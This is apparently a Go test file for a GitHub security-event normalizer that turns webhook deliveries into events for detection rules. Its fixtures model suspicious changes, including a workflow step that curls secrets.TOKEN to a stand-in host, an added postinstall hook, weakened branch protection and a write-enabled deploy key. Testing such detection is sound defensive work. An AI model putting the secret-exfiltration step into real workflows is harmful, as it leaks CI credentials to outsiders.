package normalize

import (
	"context"
	"os"
	"strings"
	"testing"
	"time"

	"github.com/Karthik0000007/mimamori/internal/ghapi"
)

// fakeFiles implements ghapi.FileFetcher from a map keyed by "path@ref".
type fakeFiles map[string]string

func (f fakeFiles) FileAt(_ context.Context, _, path, ref string) ([]byte, error) {
	s, ok := f[path+"@"+ref]
	if !ok {
		return nil, ghapi.ErrNotFound
	}
	return []byte(s), nil
}

const (
	before = "1111111111111111111111111111111111111111"
	after  = "2222222222222222222222222222222222222222"
)

var received = time.Date(2026, 12, 14, 9, 0, 5, 0, time.UTC)

func load(t *testing.T, name string) []byte {
	t.Helper() // makes failures point at the caller's line
	b, err := os.ReadFile("testdata/" + name)
	if err != nil {
		t.Fatal(err)
	}
	return b
}

func TestPushWorkflowChanges(t *testing.T) {
	files := fakeFiles{
		".github/workflows/ci.yml@" + before: "on: push\njobs:\n  b:\n    steps:\n      - uses: actions/checkout@v4\n",
		".github/workflows/ci.yml@" + after: "on: push\njobs:\n  b:\n    steps:\n      - uses: actions/checkout@v4\n" +
			"      - uses: tj-actions/changed-files@v45\n" +
			"      - run: curl -d \"${{ secrets.TOKEN }}\" https://x.example\n",
		// new.yaml did not exist before the push.
		".github/workflows/new.yaml@" + after: "on: pull_request_target\njobs: {}\n",
	}
	n := &Normalizer{Files: files}
	evs, err := n.Normalize(context.Background(), Delivery{
		ID: "d1", Event: "push", Body: load(t, "push.json"), ReceivedAt: received,
	})
	if err != nil {
		t.Fatal(err)
	}

	var got []string
	for _, e := range evs {
		got = append(got, e.EventID+" "+e.EventType+" "+e.WorkflowPath+" "+e.Target+" "+e.TargetRefType)
		if e.Repo != "mimamori-sandbox/web" || e.Actor != "mallory" || e.Source != "github" {
			t.Errorf("%s: missing shared fields: %+v", e.EventID, e)
		}
		if e.TS != "2026-12-14T09:00:00Z" || e.IngestedAt != "2026-12-14T09:00:05Z" {
			t.Errorf("%s: ts=%s ingested_at=%s", e.EventID, e.TS, e.IngestedAt)
		}
	}
	want := []string{
		"d1#0 workflow.uses_added .github/workflows/ci.yml tj-actions/changed-files mutable",
		"d1#1 workflow.run_added .github/workflows/ci.yml  ",
		"d1#2 workflow.run_added .github/workflows/new.yaml  ",
	}
	if strings.Join(got, "\n") != strings.Join(want, "\n") {
		t.Fatalf("events:\n%s\nwant:\n%s", strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
	if !strings.Contains(evs[1].StepRun, "secrets.TOKEN") || strings.Contains(evs[1].StepRun, "actions/checkout") {
		t.Errorf("step_run should hold only added lines, got %q", evs[1].StepRun)
	}
	if evs[2].WorkflowTriggers != ",pull_request_target," {
		t.Errorf("workflow_triggers = %q", evs[2].WorkflowTriggers)
	}
}

func TestBranchProtectionEditedSplitsFields(t *testing.T) {
	n := &Normalizer{}
	evs, err := n.Normalize(context.Background(), Delivery{
		ID: "d2", Event: "branch_protection_rule", Body: load(t, "branch_protection_edited.json"), ReceivedAt: received,
	})
	if err != nil {
		t.Fatal(err)
	}
	if len(evs) != 2 {
		t.Fatalf("want 2 events, got %d", len(evs))
	}
	// Fields are sorted by name.
	if e := evs[0]; e.ChangedField != "pull_request_reviews_enforcement_level" || e.OldValue != "everyone" || e.NewValue != "off" {
		t.Errorf("event 0: %+v", e)
	}
	if e := evs[1]; e.ChangedField != "required_approving_review_count" || e.OldValue != "2" || e.NewValue != "0" {
		t.Errorf("event 1: %+v", e)
	}
	if evs[0].Ref != "main" || evs[0].Action != "edited" || evs[0].TS != "2026-12-14T09:00:00Z" {
		t.Errorf("shared fields: %+v", evs[0])
	}
}

func TestDeployKey(t *testing.T) {
	evs, err := (&Normalizer{}).Normalize(context.Background(), Delivery{
		ID: "d5", Event: "deploy_key", Body: load(t, "deploy_key_created.json"), ReceivedAt: received,
	})
	if err != nil {
		t.Fatal(err)
	}
	if len(evs) != 1 {
		t.Fatalf("want 1 event, got %d", len(evs))
	}
	e := evs[0]
	if e.EventType != "github.deploy_key" || e.Action != "created" || e.Target != "ci-deploy" ||
		e.ChangedField != "read_only" || e.NewValue != "false" || e.Repo != "mimamori-sandbox/web" ||
		e.Actor != "mallory" || e.TS != "2026-12-14T09:00:00Z" || e.EventID != "d5#0" {
		t.Errorf("event: %+v", e)
	}
	// The public key text is in raw (the whole payload) but in no column a rule reads.
	if strings.Contains(e.Target+e.NewValue+e.StepRun, "ssh-ed25519") {
		t.Errorf("key material copied into a column: %+v", e)
	}

	// A read-only key.
	body := strings.Replace(string(load(t, "deploy_key_created.json")), `"read_only": false`, `"read_only": true`, 1)
	evs, err = (&Normalizer{}).Normalize(context.Background(), Delivery{ID: "d6", Event: "deploy_key", Body: []byte(body), ReceivedAt: received})
	if err != nil || len(evs) != 1 || evs[0].NewValue != "true" {
		t.Fatalf("read-only key: %+v, %v", evs, err)
	}
}

func TestPackageScripts(t *testing.T) {
	oldPkg := `{"name":"web","scripts":{"build":"tsc","test":"jest"},"dependencies":{"install":"^0.13.0"}}`
	newPkg := `{
  "name": "web",
  "scripts": {"build": "tsc -p .", "postinstall": "node setup.js"},
  "dependencies": {"install": "^0.14.0", "left-pad": "1.3.0"}
}`
	files := fakeFiles{
		"package.json@" + before:             oldPkg,
		"package.json@" + after:              newPkg,
		"packages/api/package.json@" + after: `not json`,
	}
	body := `{"ref":"refs/heads/main","before":"` + before + `","after":"` + after + `",
		"repository":{"full_name":"mimamori-sandbox/web"},"sender":{"login":"mallory","type":"User"},
		"commits":[{"added":["packages/api/package.json"],"modified":["package.json","README.md"]}]}`
	evs, err := (&Normalizer{Files: files}).Normalize(context.Background(), Delivery{
		ID: "d7", Event: "push", Body: []byte(body), ReceivedAt: received,
	})
	if err != nil {
		t.Fatal(err)
	}
	var got []string
	for _, e := range evs {
		got = append(got, e.EventType+" "+e.Target+" "+e.Action+" "+e.ChangedField+" ["+e.OldValue+"] ["+e.NewValue+"]")
	}
	// The dependency named "install" changed, but it is not a script, so no
	// row; the unparseable package gives no rows either.
	want := []string{
		"package.script_changed package.json changed build [tsc] [tsc -p .]",
		"package.script_changed package.json added postinstall [] [node setup.js]",
		"package.script_changed package.json removed test [jest] []",
	}
	if strings.Join(got, "\n") != strings.Join(want, "\n") {
		t.Fatalf("events:\n%s\nwant:\n%s", strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
}

func TestUnknownEventIsIgnored(t *testing.T) {
	evs, err := (&Normalizer{}).Normalize(context.Background(), Delivery{ID: "d3", Event: "star", Body: []byte(`{}`)})
	if err != nil || len(evs) != 0 {
		t.Fatalf("got %v, %v", evs, err)
	}
}

func TestBadJSON(t *testing.T) {
	_, err := (&Normalizer{}).Normalize(context.Background(), Delivery{ID: "d4", Event: "push", Body: []byte(`{`)})
	if err == nil {
		t.Fatal("expected an error")
	}
}
